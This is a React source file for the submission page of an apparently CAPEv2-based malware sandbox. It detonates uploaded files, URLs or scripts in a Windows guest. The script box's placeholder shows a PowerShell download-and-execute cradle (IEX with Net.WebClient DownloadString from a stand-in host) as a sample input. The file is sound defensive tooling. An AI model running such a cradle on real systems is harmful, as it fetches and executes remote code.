import { useRef, useState } from 'react'
import { api, busyMessage, CODE_LANGS, DEFAULT_TIMEOUT_SEC, TIMEOUT_CHOICES_SEC, type CodeLang, type RunOptions, type Submission } from '../api'
import { Steps, TopBar } from '../components/Chrome'
import { SandboxScene, type ScenePhase } from '../components/SandboxScene'

type Mode = 'file' | 'url' | 'code'
const TABS: { id: Mode; label: string; hint: string }[] = [
  { id: 'file', label: 'File', hint: 'UPLOAD OR FETCH' },
  { id: 'url', label: 'URL', hint: 'BROWSE IN GUEST' },
  { id: 'code', label: 'Code', hint: 'PS1 · JS · VBS …' },
]
const sleep = (ms: number) => new Promise((r) => setTimeout(r, ms))

export function SubmitPage() {
  const [mode, setMode] = useState<Mode>('file')
  const [file, setFile] = useState<File | null>(null)
  const [fetchUrl, setFetchUrl] = useState('')
  const [url, setUrl] = useState('')
  const [follow, setFollow] = useState(true)
  const [detonateDl, setDetonateDl] = useState(true)
  const [lang, setLang] = useState<CodeLang>('PS1')
  const [source, setSource] = useState('')
  const [opts, setOpts] = useState<RunOptions>({ timeoutSec: DEFAULT_TIMEOUT_SEC, route: 'tor', liveDesktop: true })
  const [phase, setPhase] = useState<ScenePhase>('idle')
  const [error, setError] = useState<string | null>(null)
  const [dragging, setDragging] = useState(false)
  const [busy, setBusy] = useState(false)
  const fileInput = useRef<HTMLInputElement>(null)

  const runner = CODE_LANGS.find((l) => l.lang === lang)!
  // Something to judge is in: the sample cube turns from grey to ember.
  const armed = mode === 'file' ? !!file || fetchUrl.trim().length > 3 : mode === 'url' ? url.trim().length > 3 : source.trim().length > 0
  const sampleLabel = mode === 'file' ? (file ? 'FILE' : fetchUrl ? 'FETCH' : 'FILE') : mode === 'url' ? 'URL' : lang

  function build(): Submission | string {
    if (mode === 'file') {
      if (file) return { kind: 'file', file }
      if (/^https?:\/\//i.test(fetchUrl)) return { kind: 'fetch', url: fetchUrl }
      return 'Drop a file, or give a link Yama should fetch it from.'
    }
    if (mode === 'url') return /^https?:\/\//i.test(url) ? { kind: 'url', url, followRedirects: follow, detonateDownloads: detonateDl } : 'Enter a full http(s) URL.'
    return source.trim() ? { kind: 'code', lang, source } : 'Paste the script to run.'
  }

  const [pull, setPull] = useState(0)

  async function detonate() {
    const sub = build()
    if (typeof sub === 'string') { setError(sub); return }
    setError(null)
    setBusy(true)
    // Every sandbox taken: say who holds them, and don't play the detonation.
    try {
      const full = busyMessage(await api.busy())
      if (full) { setError(full); setBusy(false); return }
    } catch (e) {
      setError(e instanceof Error ? e.message : String(e)); setBusy(false); return
    }
    setPhase('opening')
    const created = api.submit(sub, opts)
    created.catch(() => undefined) // handled below; avoids an "unhandled rejection" during the animation
    await sleep(500)
    setPhase('grabbing') // fire wakes, hands rise and grip
    await sleep(900)
    try {
      const id = await created
      try { sessionStorage.setItem('yama:last', String(id)) } catch { /* storage may be unavailable */ }
      // Loading: the hands drag the sample down slowly until the guest VM is up (task running).
      setPhase('pulling')
      const t0 = Date.now()
      let ready = false
      const creep = setInterval(() => {
        if (!ready) setPull(0.88 * (1 - Math.exp(-(Date.now() - t0) / 7000)))
      }, 250)
      try {
        for (;;) {
          const t = await api.getTask(id)
          // Still queued after 20 s: stop the loading animation and let the analysis page show the queue.
          if (t.status !== 'pending' || Date.now() - t0 > 20_000) break
          await sleep(api.mode === 'cape' ? 6000 : 1000)
        }
      } catch { /* the analysis page will show the error */ }
      ready = true
      clearInterval(creep)
      setPull(1) // the last yank
      await sleep(650)
      setPhase('detonating')
      await sleep(600)
      location.hash = `#/analysis/${id}`
    } catch (e) {
      setPhase('idle')
      setPull(0)
      setBusy(false)
      setError((e instanceof Error ? e.message : String(e)) || 'Submission failed.')
    }
  }

  const summary = `${mode === 'url' ? 'edge · ' : mode === 'code' ? `${lang.toLowerCase()} · ` : ''}${opts.liveDesktop ? `interactive${mode === 'file' && opts.manualStart ? ' · you start it' : ''} · until you end it` : `${opts.timeoutSec / 60} min`} · ${opts.route === 'tor' ? 'via tor' : 'no network'}`

  return (
    <div className="page">
      <TopBar active="submit" mode={api.mode} />
      <div className="submit-grid">
        <section className="hero">
          <div className="eyebrow up">MALWARE SANDBOX · CAPEv2 INSIDE</div>
          <h1 className="up d1">Judge what<br />you can't trust</h1>
          <p className="lede up d2">Detonate a file, link or script inside a sealed Windows guest, take over its desktop while it runs, and get the verdict. Then the guest burns back to a clean snapshot.</p>

          <div className="tabs up d3" role="tablist" aria-label="Submission type">
            {TABS.map((t) => (
              <button key={t.id} role="tab" aria-selected={mode === t.id} className={mode === t.id ? 'on' : ''} onClick={() => { setMode(t.id); setError(null) }}>
                {t.label}<span>{t.hint}</span>
              </button>
            ))}
          </div>
          <div className="panel up d3" role="tabpanel">
            {mode === 'file' && (
              <>
                <label
                  className={`drop ${dragging ? 'over' : ''}`}
                  onDragOver={(e) => { e.preventDefault(); setDragging(true) }}
                  onDragLeave={() => setDragging(false)}
                  onDrop={(e) => { e.preventDefault(); setDragging(false); const f = e.dataTransfer.files[0]; if (f) setFile(f) }}
                >
                  <span className="t">{file ? file.name : 'Drop a sample here'}</span>
                  <span className="m">{file ? `${(file.size / 1024).toFixed(0)} KB · click to change` : 'EXE · DLL · DOCM · XLSM · PDF · LNK · ISO · ZIP ≤ 1 GB'}</span>
                  <input ref={fileInput} type="file" hidden onChange={(e) => setFile(e.target.files?.[0] ?? null)} />
                </label>
                <label className="field">
                  <span>FETCH FROM</span>
                  <input value={fetchUrl} onChange={(e) => { setFetchUrl(e.target.value); if (e.target.value) setFile(null) }} placeholder="https://host.example/payload.zip (Yama downloads it, then detonates it)" />
                </label>
              </>
            )}
            {mode === 'url' && (
              <>
                <label className="field"><span>URL</span><input value={url} onChange={(e) => setUrl(e.target.value)} placeholder="https://suspicious.example/login" /></label>
                <p className="note">Opens the link in Edge inside the guest and records everything the page does: redirects, downloads, dropped files and network calls.</p>
                <div className="checks">
                  <label><input type="checkbox" checked={follow} onChange={(e) => setFollow(e.target.checked)} /> FOLLOW REDIRECTS</label>
                  <label><input type="checkbox" checked={detonateDl} onChange={(e) => setDetonateDl(e.target.checked)} /> DETONATE DOWNLOADS</label>
                </div>
              </>
            )}
            {mode === 'code' && (
              <>
                <div className="chips" role="radiogroup" aria-label="Script language">
                  {CODE_LANGS.map((l) => (
                    <button key={l.lang} role="radio" aria-checked={lang === l.lang} className={lang === l.lang ? 'on' : ''} onClick={() => setLang(l.lang)}>{l.lang}</button>
                  ))}
                </div>
                <label className="sr-only" htmlFor="code">Script</label>
                <textarea id="code" spellCheck={false} value={source} onChange={(e) => setSource(e.target.value)} placeholder={"$u = 'https://host.example/up.dll'\nIEX (New-Object Net.WebClient).DownloadString($u)"} />
                <div className="m">RUNS WITH {runner.runner.toUpperCase()} INSIDE THE GUEST</div>
              </>
            )}
          </div>

          <div className="options up d4">
            <label className="inline"><input type="checkbox" checked={opts.liveDesktop} onChange={(e) => setOpts({ ...opts, liveDesktop: e.target.checked })} /> Interactive</label>
            {mode === 'file' && opts.liveDesktop && (
              <label className="inline" title="The sample waits on the guest's Desktop until you double-click it"><input type="checkbox" checked={!!opts.manualStart} onChange={(e) => setOpts({ ...opts, manualStart: e.target.checked })} /> I'll start it myself</label>
            )}
            <label>Run time
              {opts.liveDesktop ? (
                <span className="fixed" title="An interactive run lasts until you end it">Until I end it</span>
              ) : (
                <select value={opts.timeoutSec} onChange={(e) => setOpts({ ...opts, timeoutSec: Number(e.target.value) })}>
                  {TIMEOUT_CHOICES_SEC.map((s) => <option key={s} value={s}>{s / 60} min</option>)}
                </select>
              )}
            </label>
            <label>Network
              <select value={opts.route} onChange={(e) => setOpts({ ...opts, route: e.target.value as RunOptions['route'] })}>
                <option value="tor">Tor only</option>
                <option value="none">Offline</option>
                <option value="vpn" disabled>VPN (coming later)</option>
              </select>
            </label>
          </div>

          <div className="go up d4">
            <button className="btn accent" onClick={detonate} disabled={busy} onMouseEnter={() => !busy && setPhase('opening')} onMouseLeave={() => !busy && setPhase('idle')} onFocus={() => !busy && setPhase('opening')} onBlur={() => !busy && setPhase('idle')}>
              {busy ? 'Detonating…' : 'Detonate'}
            </button>
            <span className="m">{summary}</span>
          </div>
          {error && <p className="error" role="alert">{error}</p>}
        </section>

        <section className="scene-wrap" aria-live="polite">
          <SandboxScene phase={phase} sampleLabel={sampleLabel} armed={armed} pull={pull} />
        </section>
      </div>
      <Steps active={busy ? 1 : 0} />
    </div>
  )
}
